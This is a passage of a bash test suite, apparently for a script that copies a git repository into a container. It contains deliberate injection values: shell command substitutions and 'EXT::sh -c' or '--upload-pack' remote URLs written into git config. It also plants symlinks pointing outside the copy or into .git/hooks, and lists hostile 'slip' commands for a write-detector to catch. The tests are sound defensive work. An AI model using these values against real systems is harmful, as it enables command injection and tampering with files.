for f in 'push :refs/heads/release' 'push +refs/heads/*:refs/heads/*' 'fetch +refs/heads/*:refs/heads/*' 'fetch +refs/heads/dev:refs/heads/dev' 'fetch +refs/heads/*:refs/remotes/other/*' 'fetch refs/tags/*:refs/tags/*' 'fetch +refs/heads/agent:refs/remotes/origin/main' 'fetch +refs/pull/7/head:refs/remotes/origin/main' 'fetch +refs/pull/*/head:refs/remotes/origin/*' 'fetch +refs/pull/7/head:refs/remotes/origin/pr/*' 'fetch +refs/pull/*/head:refs/remotes/origin/release/*' 'fetch +refs/heads/a/*:refs/remotes/origin/b/*' 'fetch +refs/heads/*/*:refs/remotes/origin/*/*' 'fetch +refs/heads/x.lock:refs/remotes/origin/x.lock' 'mirror true' 'prune true' 'tagOpt --tags' 'followRemoteHEAD always'; do
  cp "$TMP/pushes.config" "$O/.git/config"; git config --file "$O/.git/config" --add "remote.origin.${f%% *}" "${f#* }"
  make
  is "pushes: not in the copy's own settings: remote.origin.$f" "0 +refs/heads/*:refs/remotes/origin/*  1" "$RC $(git config --file "$C/.git/config" --get-all remote.origin.fetch) $(git config --file "$C/.git/config" --get-regexp '^remote\.origin\.(push|mirror|prune|tagopt|followremotehead)$') $(s --get-all "remote.origin.${f%% *}" | grep -cxF -e "${f#* }")"
done
cp "$TMP/pushes.config" "$O/.git/config"; for f in 'heads/release/*:release/*' heads/dev:dev 'pull/*/head:pull/*' 'merge-requests/*/head:mr/*/head'; do g "$O" config --add remote.origin.fetch "+refs/${f%%:*}:refs/remotes/origin/${f#*:}"; done; g "$O" config remote.origin/release.url https://example.invalid/x.git; g "$O" config remote.origin/release.fetch '+refs/heads/*:refs/remotes/origin/release/*'
make
is "pushes: lines that name a branch as it is called there, and pull requests in a folder of their own" "0 5 " "$RC $(git config --file "$C/.git/config" --get-all remote.origin.fetch | wc -l | tr -d ' ') $(git config --file "$C/.git/config" --get-all remote.origin/release.fetch)"
cp "$TMP/pushes.config" "$O/.git/config"; git config --file "$O/.git/config" remote.origin.fetch '+refs/heads/main:refs/remotes/origin/main'; for f in push.default remote.pushDefault branch.main.pushRemote branch.main.rebase pull.rebase fetch.prune merge.ff rerere.enabled gc.auto submodule.lib.url core.safecrlf core.logAllRefUpdates; do git config --file "$O/.git/config" "$f" x; done
make
is "pushes: one branch alone is fetched as before, and nothing else that git would go by is there" "0 branch.autosetupmerge branch.main.merge branch.main.remote core.repositoryformatversion fetch.output fetch.parallel lfs.skipdownloaderrors lfs.url remote.origin.fetch remote.origin.url" "$RC $(keys "$C/.git/config" | sed 's/=.*//' | grep -v '^core\.\(bare\|filemode\|ignorecase\|precomposeunicode\|symlinks\)$' | tr '\n' ' ' | sed 's/ $//')"

# Everything that stands in the settings the host reads is of a kind of its own, and nothing in
# it means more to a shell, should it ever be read by one.
world typed; bad='$(echo x >> "'"$TMP/ran"'")'; commit_in "$O" b.txt; g "$O" push -q origin main; rm -f "${TMP:?}/ran"; i=0
for k in core.sparseCheckout core.sparseCheckoutCone core.autocrlf core.eol core.safecrlf core.longpaths core.logAllRefUpdates user.name user.email user.useConfigOnly workflows.sessionBranch remote.origin.pushurl remote.origin.promisor remote.origin.partialCloneFilter remote.up.url remote.up.fetch lfs.repositoryformatversion submodule.x.url submodule.x.active "remote.$bad.url" "submodule.\`id\`.url"; do
  git config --file "$O/.git/config" "$k" "$bad"; git config --file "$O/.git/config" "remote.x$(( ++i )).url" 'EXT::sh -c x'
done; git config --file "$O/.git/config" remote.semi.url 'a;b'; git config --file "$O/.git/config" remote.two.url $'a\nb'; git config --file "$O/.git/config" remote.dash.url '--upload-pack=x'; git config --file "$O/.git/config" "remote.$bad.pushurl" https://example.invalid/x; git config --file "$O/.git/config" 'submodule.`id`.active' true; git config --file "$O/.git/config" core.longPaths maybe; git config --file "$O/.git/config" core.autocrlf lf
make
stands "typed: settings with a text for a shell in them"
is "typed: the copy has none of them" "$(printf '%s\n' core.repositoryformatversion=0 fetch.output=only-from-the-container fetch.parallel=-1 branch.autosetupmerge=false lfs.skipdownloaderrors=true 'remote.origin.fetch=+refs/heads/*:refs/remotes/origin/*' branch.main.remote=origin branch.main.merge=refs/heads/main | LC_ALL=C sort)" "$(keys "$C/.git/config" | grep -v '^core\.\(bare\|filemode\|ignorecase\|precomposeunicode\|symlinks\)=\|=file:///nonexistent/fetch-and-push-from-the-container\(/a-folder\)\{0,1\}$')"
( cd "$TMP" && bash "$C/.git/config"; sh "$C/.git/config" ) >/dev/null 2>&1 </dev/null; unspied "typed: nor does it run anything that a shell makes of the file"
is "typed: a container has them" "$bad" "$(s core.sparseCheckout)"

# The branch has a link or a file in the place of an ignored folder: the mode of that is for
# neither, and least of all for what a link leads to. Folders that all may write to, and ones
# that nobody may, by a link itself and by one on the way.
world modes_through; mkdir -p "$OUTSIDE"/theirs/{open,closed,way}/sub/x; printf 'x\n' > "$OUTSIDE/theirs/open/sub/f"; chmod 600 "$OUTSIDE/theirs/open/sub/f"; chmod 700 "$OUTSIDE"/theirs/{open,closed,way}{/sub/x,/sub,}; WATCH=("$OUTSIDE/theirs")
mkdir "$O/deep"; for f in open closed; do ln -s "$OUTSIDE/theirs/$f" "$O/$f"; done; ln -s "$OUTSIDE/theirs/way" "$O/deep/way"; for f in file_open file_closed deep/kept; do printf 'main\n' > "$O/$f"; done; g "$O" add -f .; g "$O" commit -qm links; g "$O" push -q origin main
g "$O" checkout -qb feat/x; g "$O" rm -rq --cached open closed deep/way file_open file_closed; rm -f "${O:?}"/{open,closed,deep/way,file_open,file_closed}; printf '/open/\n/closed/\n/file_open/\n/file_closed/\n/deep/way/\n' >> "$O/.gitignore"; g "$O" add .gitignore; g "$O" commit -qm less
mkdir -p "$O"/{open,closed,deep/way,file_open,file_closed}/sub/x; for f in open closed deep/way file_open file_closed; do printf 'x\n' > "$O/$f/sub/x/f"; done; chmod 777 "$O"/{open,file_open}{/sub/x,/sub,}; chmod 555 "$O"/{closed,deep/way,file_closed}{/sub/x,/sub,}
make
stands "modes_through: links and files of the branch in the place of ignored folders"
is "modes_through: what the links lead to has its modes" "700 700 700 700 700 700 700 700 700" "$(for f in open closed way; do for i in /sub/x /sub ""; do p_stat_mode "$OUTSIDE/theirs/$f$i"; done; done | tr '\n' ' ' | sed 's/ $//')"
is "modes_through: the files are as git has them" "main main 644 644" "$(cat "$C/file_open" "$C/file_closed" | tr '\n' ' ')$(p_stat_mode "$C/file_open") $(p_stat_mode "$C/file_closed")"
chmod 755 "$O"/{closed,deep/way,file_closed}{,/sub,/sub/x}

# An ignored folder that nobody may write to, and beside it one with a file of the branch in it.
world closed_folder; printf '/dist/\n/out/\n' >> "$O/.gitignore"; g "$O" add .gitignore; commit_in "$O" dist/keep.txt main; g "$O" push -q origin main; g "$O" checkout -qb feat/x; g "$O" rm -rq --cached dist; g "$O" commit -qm less
for f in dist/keep.txt dist/deep/other out/deep/other; do mkdir -p "$O/${f%/*}"; printf 'mine\n' > "$O/$f"; done; chmod 500 "$O/dist/deep" "$O/out/deep"; chmod 555 "$O/dist" "$O/out"
make
stands "closed_folder: folders nobody may write to, one with a file of the branch in it"
is "closed_folder: that one is as git has it, and that is said" "keep.txt main NOTE: not in the copy, since its branch has something of its own there: dist/ " "$(ls -A "$C/dist") $(cat "$C/dist/keep.txt") $(said)"
is "closed_folder: the other comes, with its modes" "mine 555 500" "$(cat "$C/out/deep/other") $(p_stat_mode "$C/out") $(p_stat_mode "$C/out/deep")"
chmod 755 "$O"/{dist,out}{,/deep}

# In the place of a submodule the original's branch has a folder of its own.
world in_module; g "$O" submodule add -q "$TMP/remote/lib0.git" lib; g "$O" submodule add -q "$TMP/remote/lib0.git" unused; g "$O" commit -qm lib; g "$O" push -q origin main; g "$O" checkout -qb feat/x; g "$O" config --unset submodule.unused.url
g "$O" rm -rqf lib unused; g "$O" config submodule.lib.url x; g "$O" commit -qm less; mkdir -p "$O/lib/node_modules" "$O/unused"; printf 'node_modules/\n' >> "$O/.git/info/exclude"; for f in lib/node_modules/f lib/untracked unused/1.env; do printf 'x\n' > "$O/$f"; done
make
stands "in_module: ignored files where the branch has submodules" 'HEAD|.|main' 'HEAD|lib|-'
is "in_module: none is in the submodule, nor where it is not in use" ".git .gitignore a.txt " "$(ls -A "$C/lib" | LC_ALL=C sort | tr '\n' ' ')$(ls -A "$C/unused")"
is "in_module: which is said" "NOTE: not in the copy, since its branch has something of its own there: lib/node_modules/ and 1 more " "$(said)"

# ── The gate ─────────────────────────────────────────────────────────────────

# All that copy-make.sh writes goes through one section of it. So outside of that there are only
# these commands: functions of the script, what bash itself has, and a few programs that read.
# Everything else is refused, and so is what these can write with, and a redirection to a file
# that is not in the temporary folder. The script is split into commands by words.pl; what is in
# `alone` may stand there although it writes, or is git, which only reads there.
if ! perl -e 1 2>/dev/null; then skip "gate: no perl to read the script with"; else
cat > "$TMP/words.pl" <<'PL'
# words.pl <script>: "<line> C <word> <arguments>" for each command in it, and "<line> R <operator>
# <file>" for each redirection, as bash would split them; with "<line> F <name>" where a function
# begins and "<line> E" where it ends. What bash makes of a variable it does not know.
use strict; use warnings;
local $/; open my $f, '<', $ARGV[0] or die; our $s = <$f>; our $p = 0; our @here;
sub at { 1 + (substr($s, 0, $p) =~ tr/\n//) }
sub fail { die "words.pl: line " . at() . ": $_[0]: " . substr($s, $p, 60) . "\n" }
sub out { my $t = join ' ', @_; $t =~ s/\n/ /g; print "$t\n" }
sub squote { $s =~ /\G'[^']*'/gc or fail "quote"; }
sub at_pos(&) { pos($s) = $p; my $r = $_[0]->(); $p = pos($s) if $r; $r }
sub arith { # after (( or $((: up to the matching ))
  my $d = 2;
  while ($d > 0) {
    my $c = substr($s, $p, 1); fail "arithmetic" if $c eq '';
    if ($c eq '(') { $d++; $p++ } elsif ($c eq ')') { $d--; $p++ }
    elsif ($c eq '$') { dollar() } elsif ($c eq '"') { dquote() } elsif ($c eq '\\') { $p += 2 } else { $p++ }
  }
}
sub dollar { # at $
  my $two = substr($s, $p, 2);
  if (substr($s, $p, 3) eq '$((') { $p += 3; arith() }
  elsif ($two eq '$(') { $p += 2; commands(')') }
  elsif ($two eq '${') { $p += 2; brace() }
  elsif ($two eq "\$'") { $p += 2; while (substr($s, $p, 1) ne "'") { $p += substr($s, $p, 1) eq '\\' ? 2 : 1; fail "quote" if $p > length $s } $p++ }
  else { $p++ }
}
sub brace { # after ${, up to its }
  while (1) {
    my $c = substr($s, $p, 1); fail "brace" if $c eq '';
    if ($c eq '}') { $p++; return } elsif ($c eq '$') { dollar() } elsif ($c eq '"') { dquote() }
    elsif ($c eq "'") { $p = index($s, "'", $p + 1) + 1 or fail "quote" } elsif ($c eq '\\') { $p += 2 } elsif ($c eq '`') { $p++; commands('`') } else { $p++ }
  }
}
sub dquote { # at "
  $p++;
  while (1) {
    my $c = substr($s, $p, 1); fail "double quote" if $c eq '';
    if ($c eq '"') { $p++; return } elsif ($c eq '\\') { $p += 2 } elsif ($c eq '$') { dollar_in_quotes() } elsif ($c eq '`') { $p++; commands('`') } else { $p++ }
  }
}
sub dollar_in_quotes { if (substr($s, $p, 2) eq "\$'") { $p++ } elsif (substr($s, $p, 2) eq '${') { $p += 2; brace_in_quotes() } else { dollar() } }
sub brace_in_quotes { # as brace(), where a ' is itself
  while (1) {
    my $c = substr($s, $p, 1); fail "brace" if $c eq '';
    if ($c eq '}') { $p++; return } elsif ($c eq '$') { substr($s, $p, 2) eq "\$'" ? dollar() : dollar_in_quotes() } elsif ($c eq '"') { dquote() }
    elsif ($c eq '\\') { $p += 2 } elsif ($c eq '`') { $p++; commands('`') } else { $p++ }
  }
}
sub word { # one word, as it is written; '' where there is none
  my $from = $p;
  while ($p < length $s) {
    my $c = substr($s, $p, 1);
    if ($c =~ /[\s;&|<>]/) { last unless $c =~ /[<>]/ && substr($s, $p, 2) =~ /^[<>]\($/ && $p == $from; $p += 2; commands(')'); next }
    if ($c eq ')') { last }
    if ($c eq '(') {
      my $b = substr($s, $from, $p - $from);
      if ($b =~ /^[A-Za-z_]\w*(\[.*\])?\+?=$/s) { $p++; array(); last }
      if ($b =~ /[@!?*+]$/) { $p++; pattern(); next }
      last;
    }
    if ($c eq '[' && substr($s, $from, $p - $from) =~ /^[A-Za-z_]\w*$/) { # a subscript, with blanks in it
      my $d = 0; my $q = $p;
      while ($p < length $s) { my $c = substr($s, $p, 1); if ($c eq '$') { dollar(); next } if ($c eq '"') { dquote(); next } $d++ if $c eq '['; $d-- if $c eq ']'; $p++; last if !$d }
      if (substr($s, $p, 2) !~ /^\+?=/) { $p = $q + 1 } next;
    }
    if ($c eq "'") { my $e = index($s, "'", $p + 1); fail "quote" if $e < 0; $p = $e + 1 }
    elsif ($c eq '"') { dquote() } elsif ($c eq '$') { dollar() } elsif ($c eq '`') { $p++; commands('`') } elsif ($c eq '\\') { $p += 2 } else { $p++ }
  }
  substr($s, $from, $p - $from);
}
sub array { while (1) { blanks(1); if (substr($s, $p, 1) eq ')') { $p++; return } my $w = word(); fail "array" if $w eq '' } }
sub pattern { while (1) { my $c = substr($s, $p, 1); fail "pattern" if $c eq ''; if ($c eq ')') { $p++; return } if ($c eq '(') { $p++; pattern() } elsif ($c eq '"') { dquote() } elsif ($c eq "'") { $p = index($s, "'", $p + 1) + 1 } elsif ($c eq '$') { dollar() } elsif ($c eq '\\') { $p += 2 } else { $p++ } } }
sub blanks { # and comments; with lines where asked
  my $lines = shift;
  while (1) {
    if (substr($s, $p, 2) eq "\\\n") { $p += 2 } elsif (substr($s, $p, 1) =~ /[ \t]/) { $p++ }
    elsif (substr($s, $p, 1) eq '#' && ($p == 0 || substr($s, $p - 1, 1) =~ /[\s;(]/)) { $p++ while $p < length $s && substr($s, $p, 1) ne "\n" }
    elsif ($lines && substr($s, $p, 1) eq "\n") { newline() } else { return }
  }
}
sub newline { $p++; for my $end (splice @here) { while (1) { my $e = index($s, "\n", $p); fail "here" if $e < 0; my $l = substr($s, $p, $e - $p); $p = $e + 1; $l =~ s/^\t+//; last if $l eq $end } } }
sub test { while (1) { blanks(1); if (substr($s, $p, 2) =~ /^(&&|\|\|)$/) { $p += 2; next } my $c = substr($s, $p, 1); if ($c =~ /[()<>]/) { $p++; next } my $w = word(); fail "test" if $w eq ''; return if $w eq ']]'; if ($w eq '=~') { blanks(); my $d = 0; while ($p < length $s) { my $c = substr($s, $p, 1); if ($c eq '"') { dquote(); next } if ($c eq '$' && substr($s, $p + 1, 1) =~ /[\w{(']/) { dollar(); next } if ($c eq '\\') { $p += 2; next } if ($c eq '[') { $s =~ /\G/g; pos($s) = $p; if ($s =~ /\G\[\^?\]?[^\]]*\]/gc) { $p = pos $s; next } } $d++ if $c eq '('; $d-- if $c eq ')'; last if $c =~ /\s/ && $d <= 0; $p++ } } } }
sub commands { # up to $end: ')' of a subshell or $(…), '`', or '' for all
  my $end = shift; my $first = 1; my ($name, @args, $line); my @cases;
  my $done = sub { out($line, 'C', $name, @args) if defined $name; undef $name; @args = (); $first = 1 };
  while (1) {
    blanks();
    my $c = substr($s, $p, 1); my $two = substr($s, $p, 2);
    if ($c eq '') { $done->(); fail "end" if $end ne ''; return }
    if ($c eq "\n") { $done->(); newline(); next }
    if ($end eq '`' && $c eq '`') { $done->(); $p++; return }
    if (@cases && $cases[-1] && $first) { # a pattern of a case
      blanks(1); if (substr($s, $p, 4) eq 'esac' && substr($s, $p + 4, 1) =~ /[\s;)]/) { pop @cases; $p += 4; $first = 0; next }
      $p++ if substr($s, $p, 1) eq '('; pattern(); $cases[-1] = 0; next;
    }
    if ($two eq ';;' || $two eq ';&') { $done->(); $p += substr($s, $p, 3) eq ';;&' ? 3 : 2; $cases[-1] = 1; next }
    if ($two =~ /^(&&|\|\||\|&)$/) { $done->(); $p += 2; next }
    if ($c eq ';' || ($c eq '&' && $two ne '&>') || $c eq '|') { $done->(); $p++; next }
    if ($c eq ')') { $done->(); fail "a ) too many" if $end ne ')'; $p++; return }
    if ($c eq '(') {
      if ($first && $two eq '((') { $p += 2; arith(); $first = 0; next }
      fail "a (" unless $first; $p++; commands(')'); $first = 0; next;
    }
    if (substr($s, $p, 60) =~ /^((?:\d+|\{\w+\})?)(&>>|&>|<<<|<<-|<<|<>|>>|>\||>&|<&|<|>)/ && substr($s, $p, 60) !~ /^[<>]\(/) {
      my $op = $2; $p += length("$1$2"); blanks(); my $l = at(); my $w = word();
      if ($op =~ /^<<-?$/) { (my $e = $w) =~ s/['"\\]//g; push @here, $e } elsif ($op ne '<<<') { out($l, 'R', $op, $w) }
      next;
    }
    my $l = at(); my $w = word(); fail "word" if $w eq '';
    if (!$first) { push @args, $w if defined $name; next }
    if ($w =~ /^[A-Za-z_]\w*(\[.*\])?\+?=/s) { next }
    if (substr($s, $p, 2) eq '()') { $p += 2; out($l, 'F', $w); blanks(1); my $from = $p; if (substr($s, $p, 1) eq '(') { $p++; commands(')') } else { word(); commands('}') } out(at(), 'E'); $first = 0; next }
    if ($w =~ /^(if|then|else|elif|while|until|do|!|time)$/) { next }
    if ($w eq '{') { commands('}'); $first = 0; next }
    if ($w eq '}') { fail "a } too many" if $end ne '}'; return }
    if ($w =~ /^(fi|done)$/) { $first = 0; next }
    if ($w eq 'esac') { pop @cases; $first = 0; next }
    if ($w eq '[[') { test(); $first = 0; next }
    if ($w eq 'for') { blanks(); if (substr($s, $p, 2) eq '((') { $p += 2; arith() } else { while (substr($s, $p, 1) !~ /[;\n]/) { word(); blanks() } } $first = 0; next }
    if ($w eq 'case') { blanks(); word(); blanks(1); word() eq 'in' or fail "case"; push @cases, 1; next }
    if ($w =~ /^(exec|command|builtin)$/ && substr($s, $p) !~ /^\s+-/) { out($l, 'C', $w); next }
    $name = $w; $line = $l; $first = 0;
  }
}
commands('');
PL
cat > "$TMP/policy.awk" <<'AWK'
# What the lines of words.pl may be outside of the section from <from> to <to>: `alone` has the
# commands that may stand there although they write, each on a line; `readers`, `builtins` and
# `variables` the first words that are allowed. Prints all others.
BEGIN {
  n = split(ENVIRON["alone"], one, "\n"); for (i = 1; i <= n; i++) if (one[i] != "") only[one[i]] = 1
  n = split(ENVIRON["readers"] " " ENVIRON["builtins"], w, " "); for (i = 1; i <= n; i++) allowed[w[i]] = 1
  n = split(ENVIRON["variables"], w, "\n"); for (i = 1; i <= n; i++) allowed[w[i]] = 1
}
NR == FNR { if ($2 == "F") { allowed[$3] = 1; } next }
$1 >= from && $1 < to { next }
$2 == "R" { if ($3 ~ />/ && $4 !~ /^("\$(TMP|ERR|stand|cond|PRINTED)["\/.]|"\$ERR"|\/dev\/null$|&|[0-9-]$|"\$(words|VOICE|out|err)"$)/) print $1 ": " $3 " " $4; next }
$2 != "C" { next }
{
  text = $0; sub(/^[0-9]+ C /, "", text)
  for (a in only) if (index(text, a) == 1) { seen[a] = 1; next }
  bad = !($3 in allowed) || $3 ~ /^(remove|emptied|undone|unlock|as_git|watched)$/
  if ($3 == "watched" && $4 == "head") bad = 0
  if ($3 == "find" && text ~ / -(delete|exec|execdir|ok|okdir|fprint|fprint0|fprintf|fls)( |$)/) bad = 1
  if ($3 == "sort" && text ~ / (-[a-zA-Z]*o|--output)/) bad = 1
  if ($3 == "sed" && text ~ / (-[a-zA-Z]*i|--in-place)|[;\/' ]w /) bad = 1
  if ($3 == "awk" && text ~ /system *\(|\| *"|print[^;}]*[^a-z]> */) bad = 1
  if ($3 == "records" && $5 !~ /^(there|into)$/) bad = 1
  if ($3 == "trap" && $4 !~ /^'?('|exit|STOP=|leave|-)/) bad = 1
  if (bad) print $1 ": " substr(text, 1, 160)
}
END { for (a in only) if (!(a in seen)) print "not there any more: " a }
AWK
export alone='mkdir -m 500 "$TMP/empty"
mkdir -m 700 -- "$half"
mktemp -d "${TMPDIR:-/tmp}/copy-make.XXXXXX"
mkfifo "$TMP/life"
undone "$half"
undone "$TMP"
emptied "${TOPS["$half"]}"
as_git "$stand" "$way" ls-files
as_git "$stand" "$way" check-ignore
git -C / -c core.hooksPath=/dev/null -c core.fsmonitor=false "$@"
git -C / -c core.hooksPath=/dev/null -c core.fsmonitor=false config --list
source "$ENGINE/sandbox-common.sh"
xargs -0 -n "$1" -P 8 sh -c '\''"$@" >> "$SUMS.$$"; exit 0'\'' sh "${sum[@]}"'
export readers='awk cat df find gnustat grep head ls ps readlink sed sleep sort stat tr uniq wc /usr/bin/stat'
export builtins=': _ac_q _ac_term break cd command continue declare exec exit export false hash jobs kill local mapfile printf pwd read return set shift shopt trap true type ulimit unset wait'
export variables='"${STAT[@]}"
"${STAT[@]:0:1}"
"${STAT[0]}"
"${list[@]}"
"${sum[@]}"
"$SKIP"
"${@:2}"
"$2"'
elsewhere() {  # <script>: the commands outside of the section that are none of these
  perl "$TMP/words.pl" "$1" > "$TMP/words" || { printf 'it cannot be read\n'; return; }
  awk -v from="$(grep -n '^# ── The gate ─' "$1" | cut -d: -f1)" -v to="$(grep -n '^# ── Paths ─' "$1" | cut -d: -f1)" -f "$TMP/policy.awk" "$TMP/words" "$TMP/words"
}
is "gate: no line elsewhere writes" "" "$(elsewhere "$SCRIPT")"
# And that this sees one, however it is put.
unseen=""; while IFS= read -r f; do
  SLIP="$f" awk '{ print } /^stays\(\) \{/ { print "  " ENVIRON["SLIP"] }' "$SCRIPT" > "$TMP/slip.sh"
  [[ -n "$(elsewhere "$TMP/slip.sh")" ]] || unseen+="$f; "
done <<'SLIPS'
if rm -f "$to/x"; then :; fi
while mkdir "$to/x"; do break; done
/bin/rm -f "$to/x"
env chmod 755 "$to/x"
bash -c 'rm -f "$1"' x "$to/x"
printf '%s\0' "$to/x" | xargs -0 -n 20 chmod 755
"${CP[@]}" a "$to/x"
watched cp a "$to/x"
sort -o "$to/x" a
printf ' # '; rm -f "$to/x"
as_git "$to" "$folder" read-tree HEAD
find "$to" -type f -delete
find "$to" -exec rm {} +
sed -i s/a/b/ "$to/x"
printf x > "$to/x"
printf x >> "$folder/x"
{ printf x; } >"$DEST/x"
: >| "$to/x"
exec {fd}>"$to/x"
x="$(rm -f "$to/x")"
mapfile -t x < <(touch "$to/x"; ls)
for f in a; do ln -s a "$to/$f"; done
case a in a) mv a "$to/x" ;; esac
eval 'rm x'
. "$to/x"
command rm -f "$to/x"
exec cp a "$to/x"
[[ -n "" ]] || cp a "$to/x"
! rmdir "$to/x"
$tool "$to/x"
unlock "$to/x"
remove "$to/x"
git -C "$folder" checkout x
awk '{ print > "/x" }' a
records list rm "$to/x"
x=1 touch "$to/x"
python3 -c x
tee "$to/x" < a
SLIPS
is "gate: a line that does would be seen" "" "$unseen"
unset alone readers builtins variables
fi
gate_section="$(sed -n '/^# ── The gate ─/,/^# ── Paths ─/p' "$SCRIPT")"
# And in the section each function that writes asks the gate, or is one that only those use.
is "gate: in its section" "" "$(awk '/^[a-z_]+\(\) \{/ { name = $1; sub(/\(.*/, "", name); body[name] = "" } name { body[name] = body[name] $0 "\n" } END { for (n in body) if (body[n] ~ /(^|[ (;{!])(mkdir|rmdir|rm|chmod|chflags|touch|cat) / && body[n] !~ /gate|breach / && n !~ /^(remove|emptied|undone|unlock)$/) print n }' <<< "$gate_section")"

# Each function of the section by itself, with a link on the way, a step back, and a folder that
# is none of the script's: nothing is done there, and the copy ends.
through_gate() {  # <function> <argument>…: 0 where it went on
  ( cd "$TMP/gated/from" && printf 'mine\n' | bash -c 'source "$1"; ERR=/dev/null VOICE=2; '"$(sed -n '/^say() /p; /^die() /p; /^refuse() /p; /^not_stuck() /p; /^shown() {/,/^}/p; /^timed() {/,/^}/p' "$SCRIPT")"'
'"$gate_section"'
    TMP="$2/tmp" DEST="$2/copy"; TOPS["$DEST"]="$2/held"; TOPS["$TMP"]="$TMP"; CP=(cp); no_jobs() { :; }; "${@:3}"' bash "$ENGINE_DIR/sandbox-common.sh" "$TMP/gated" "$@" ) >"$TMP/out" 2>"$TMP/err"
}
mkdir -p "$TMP/gated"/{copy/a/b,tmp,from} "$OUTSIDE/gated/deep"; printf 'theirs\n' | tee "$OUTSIDE/gated/f" > "$OUTSIDE/gated/deep/f"; printf 'mine\n' > "$TMP/gated/from/n"; ln -s copy "$TMP/gated/held"; ln -s "$OUTSIDE/gated" "$TMP/gated/copy/link"; ln -s "$OUTSIDE/gated" "$TMP/gated/copy/a/link"
d="$TMP/gated/copy" was="$(snap "$OUTSIDE/gated")" bad=""
for f in "$d/link/f" "$d/link/deep/f" "$d/a/link/new" "$d/a/link/new/er" "$d/../copy/a/b/f" "$d/a/../../../f" "$d/a//b/f" "$d/a/./b/f" "$d/a/.." "$d/a/" "$d" "$OUTSIDE/gated/f" "$TMP/gated/from/n" "$TMP/gated/copyist/f" "gated/copy/a/f" ""; do
  for i in "put" "gone" "folders" "way_to" "empty" "bring" "bring_as n" "into"; do
    call=("$i" "$f"); case "$i" in way_to|bring) [[ "$f" != "$d/a/" && "$f" != "$d" ]] || continue; [[ "$i" == way_to ]] || call+=(n) ;; "bring_as n") call=(bring_as n "$f") ;; into) [[ "$f" != "$d/a/" && "$f" != "$d" && "$f" != "$d/a/.." ]] || continue; call=(into "$f" "$f" init -q) ;; esac
    ! through_gate "${call[@]}" || bad+=" $i:${f#"$TMP"}"; [[ "$(<"$TMP/err")" == *'on the way to'* ]] || bad+=" $i:${f#"$TMP"}:$(head -c 90 "$TMP/err")"
  done
done
is "gate: no function goes through a link, back, or elsewhere" "" "$bad"
is "gate: and nothing is changed there" "$was theirs" "$(snap "$OUTSIDE/gated") $(cat "$OUTSIDE/gated/f")"
bad=""; for i in "put $d/a/f" "gone $d/a/f" "way_to $d/a/c/d" "folders $d/a/e $d/a/g" "empty $d/a/e" "bring $d/a n" "bring_as n $d/a/m" "gone $d/a/link" "into $d/a/c $d/a/c init -q"; do through_gate $i || bad+=" $i: $(<"$TMP/err")"; done
is "gate: but where real folders lead" " a/b a/c a/g a/m a/n" "$bad $(cd "$d" && find a -mindepth 1 -maxdepth 1 | LC_ALL=C sort | tr '\n' ' ' | sed 's/ $//')"
# A git directory is made where nothing is, and never in a folder that is not of its own making.
bad=""; for i in "new_git $d/a/b/git $d/a sha1" "new_git $d/a/b $d/a sha1"; do ! through_gate $i || bad+=" $i"; done; mkdir "$d/theirs"; ! through_gate new_git "$d/theirs/x" "$d/a" sha1 || bad+=" in a folder that was there"
through_gate new_git "$d/.git" "$d/a" sha1 || bad+=" $(<"$TMP/err")"; is "gate: a git directory only where nothing is" " HEAD" "$bad $(ls "$d/.git/HEAD" 2>/dev/null | sed 's,.*/,,')"
# The copy's own folder, exchanged for a link.
mv "$d" "$TMP/gated/was"; rm -f "$TMP/gated/held"; ln -s was "$TMP/gated/held"; ln -s "$OUTSIDE/gated" "$d"
bad=""; for i in "put $d/f" "gone $d/f" "way_to $d/x" "folders $d/x" "bring $d n" "bring_as n $d/x"; do ! through_gate $i || bad+=" $i"; done
is "gate: nor where the copy itself is another folder by now" " $was" "$bad $(snap "$OUTSIDE/gated")"

# The branch has links, files and folders in every place where the original has something
# that is ignored, at the top and deep down: what the links lead to stays as it is.
host="$OUTSIDE/host"; mkdir -p "$host"/{folder/sub/p,closed}; for f in file folder/f folder/p.env folder/sub/p/f closed/f; do printf 'LEAK\n' > "$host/$f"; done; printf 'x\n' > "$host/folder/config"; chmod 640 "$host/file"; chmod 710 "$host/folder/sub"; chmod 500 "$host/closed"
branches=(to_folder to_closed to_file to_nothing up to_git file folder folder_of_links); originals=(folder closed file link mixed); depths=("" /deep/er)
world anywhere; g "$O" submodule add -q "$TMP/remote/lib0.git" mod; mkdir "$O/in"; printf 'x\n' > "$O/in/a"
for b in "${branches[@]}"; do for o in "${originals[@]}"; do for d in "${depths[@]}"; do
  way="$O/w/$b/$o$d"; mkdir -p "$way"; printf 'x\n' > "$way/kept"
  for f in p p.env; do case "$b" in
    to_folder) ln -s "$host/folder" "$way/$f" ;; to_closed) ln -s "$host/closed" "$way/$f" ;; to_file) ln -s "$host/file" "$way/$f" ;; to_nothing) ln -s "$host/folder/new" "$way/$f" ;;
    up) ln -s "$([[ -z "$d" ]] || printf ../../)../../../../../outside/host/folder" "$way/$f" ;; to_git) ln -s "$([[ -z "$d" ]] || printf ../../)../../../.git/hooks" "$way/$f" ;; file) printf 'main\n' > "$way/$f" ;; folder) mkdir "$way/$f"; printf 'main\n' > "$way/$f/f" ;;
    folder_of_links) mkdir "$way/$f"; for i in f sub p.env; do ln -s "$host/folder" "$way/$f/$i"; done ;; esac; done
done; done; done
special=(.ai-containers hooks modules objects config info refs index); for f in "${special[@]}"; do ln -s "$host/folder" "$O/$f"; done
g "$O" add -f .; g "$O" commit -qm links; g "$O" push -q origin main; g "$O" checkout -qb feat/x
g "$O" rm -rqf w "${special[@]}"; g "$O" commit -qm less
printf 'p\n*.env\n/.ai-containers/\n/hooks/\n/modules/\n/objects/\n/config\n/info/\n/refs/\n/index\n' >> "$O/.git/info/exclude"
for f in .ai-containers hooks modules/mod objects/pack info refs/heads; do mkdir -p "$O/$f"; printf 'mine\n' > "$O/$f/f"; done; for f in config index; do printf 'mine\n' > "$O/$f"; done
for b in "${branches[@]}"; do for o in "${originals[@]}"; do for d in "${depths[@]}"; do
  way="$O/w/$b/$o$d"; mkdir -p "$way"; printf 'x\n' > "$way/kept"
  for f in p p.env; do case "$o" in
    folder|closed) mkdir -p "$way/$f/sub"; printf 'mine\n' | tee "$way/$f/f" > "$way/$f/sub/f"; [[ "$o" == folder ]] || chmod 500 "$way/$f/sub" "$way/$f" ;;
    file) printf 'mine\n' > "$way/$f" ;; link) ln -s "$host/folder" "$way/$f" ;; mixed) mkdir -p "$way/$f/sub/p"; printf 'mine\n' | tee "$way/$f/new" "$way/$f/config" "$way/$f/sub/p/f" > "$way/$f/p.env"; ln -s "$host/folder" "$way/$f/sub/l" ;; esac; done
done; done; done
